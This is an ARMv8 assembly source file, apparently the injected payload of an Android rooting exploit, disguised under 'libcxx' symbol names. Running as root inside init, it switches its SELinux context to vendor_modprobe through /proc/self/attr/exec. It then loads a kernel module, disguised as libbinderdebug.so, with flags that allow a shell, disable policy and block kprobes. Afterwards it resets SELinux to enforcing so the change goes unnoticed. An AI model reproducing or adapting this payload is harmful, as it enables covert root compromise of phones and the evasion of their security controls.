.arch armv8-a

.include "include.inc"

.global libcxx_start
.global libcxx_data
.global libcxx_len
.global libcxx_first_inst_copy
.global libcxx_ko_target_off
.global libcxx_stage_mode_off

.data

libcxx_data:

mutex_file:
    .asciz "/dev/df"
exe_path:
    .asciz "/vendor/bin/insmod"
selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
enforce_path:
    .asciz "/sys/fs/selinux/enforce"
enforce_one:
    .asciz "1"
mk_r0:
    .asciz "/dev/dfr0"
mk_r1:
    .asciz "/dev/dfr1"
mk_m0:
    .asciz "/dev/dfm0"
ko_dst:
    .asciz "/data/user_de/0/df.root/kko"
p_nokprobe:
    .asciz "nokprobe=1"
p_allow_shell:
    .asciz "allow_shell=1"
p_nopolicy:
    .asciz "nopolicy=1"
    .balign 4
stage_mode:
    .byte 0                                 /* 0=single insmod, 1=two-stage */
    .skip 3, 0
    .balign 4
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
ko_target_end:
    .skip 9, 0                              /* capacity 40B */

    .balign 4
libcxx_ko_target_off:
    .int ko_target - libcxx_data
libcxx_stage_mode_off:
    .int stage_mode - libcxx_data

    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!
    stp x19, x20, [sp, #-16]!

    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return

    mov     x8, SYS_gettid
    svc     0
    cmp     w0, #1
    bne     return

    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, return

    sub     sp, sp, 16

    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]

    mov     w9, #200
hk_retry:
    mov     x8, SYS_clone
    add     x4, sp, 8
    mov     x3, xzr
    mov     x2, xzr
    mov     x1, xzr
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    cmp     w0, #0
    bge     hk_ok
    sub     w9, w9, #1
    cbnz    w9, hk_retry
    mov     x0, -100
    adr     x1, mutex_file
    mov     x2, xzr
    mov     x8, #35
    svc     0
    b       return
hk_ok:
    str     w0, [sp, 8]
    add     sp, sp, 16

    cbnz    w0, return

    /* worker child */
    sub     sp, sp, 160

    adr     x9, stage_mode
    ldrb    w9, [x9]
    cbz     w9, single_stage

    /* two-stage step 1: insmod fast stager carrier */
    adr     x0, exe_path
    str     x0, [sp, 0]
    adr     x0, ko_target
    str     x0, [sp, 8]
    str     xzr, [sp, 16]
    mov     x0, sp
    bl      fork_insmod
    cbnz    w0, stage2_fail

    /* two-stage step 2: insmod staged KKO directly with KKO flags */
    adr     x0, exe_path
    str     x0, [sp, 32]
    adr     x0, ko_dst
    str     x0, [sp, 40]
    adr     x0, p_nokprobe
    str     x0, [sp, 48]
    adr     x0, p_allow_shell
    str     x0, [sp, 56]
    adr     x0, p_nopolicy
    str     x0, [sp, 64]
    str     xzr, [sp, 72]
    add     x0, sp, #32
    bl      fork_insmod
    cbnz    w0, stage2_fail
    /* KKO loaded: restore SELinux enforcing before success markers */
    mov     x0, -100
    adr     x1, enforce_path
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, enforce_done
    mov     w19, w0
    mov     x0, x19
    adr     x1, enforce_one
    mov     x2, #1
    mov     x8, #SYS_write
    svc     0
    mov     x0, x19
    mov     x8, #SYS_close
    svc     0
enforce_done:
    adr     x1, mk_r0
    b       mark_rc
stage2_fail:
    adr     x1, mk_r1
    b       mark_rc

single_stage:
    /* legacy single-stage: insmod ko_target with KKO flags */
    adr     x0, exe_path
    str     x0, [sp, 0]
    adr     x0, ko_target
    str     x0, [sp, 8]
    adr     x0, p_nokprobe
    str     x0, [sp, 16]
    adr     x0, p_allow_shell
    str     x0, [sp, 24]
    adr     x0, p_nopolicy
    str     x0, [sp, 32]
    str     xzr, [sp, 40]
    mov     x0, sp
    bl      fork_insmod
    adr     x1, mk_r0
    cbz     w0, mark_rc
    adr     x1, mk_r1

mark_rc:
    bl      mkfile

    adr     x1, mk_m0
    bl      mkfile

worker_exit:
    mov     x0, #0
    mov     x8, #SYS_exit
    svc     0

/* x1 = marker path */
mkfile:
    mov     x0, -100
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0
    ret

/* x0 = argv; returns exit code in w0 */
fork_insmod:
    stp     x29, x30, [sp, #-48]!
    str     x19, [sp, #16]
    mov     x19, x0
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cmp     w0, #0
    b.lt    fi_fail
    cbz     w0, fi_child
    add     x1, sp, #24
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, #SYS_wait4
    svc     0
    ldr     w0, [sp, #24]
    lsr     w0, w0, #8
    and     w0, w0, #0xff
    b       fi_out
fi_fail:
    mov     x0, #255
fi_out:
    ldr     x19, [sp, #16]
    ldp     x29, x30, [sp], #48
    ret
fi_child:
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx
    mov     x8, #SYS_write
    svc     0
    ldr     x0, [x19]
    mov     x1, x19
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
    mov     x0, #127
    mov     x8, #SYS_exit
    svc     0

return:
    ldp x19, x20, [sp], #16
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
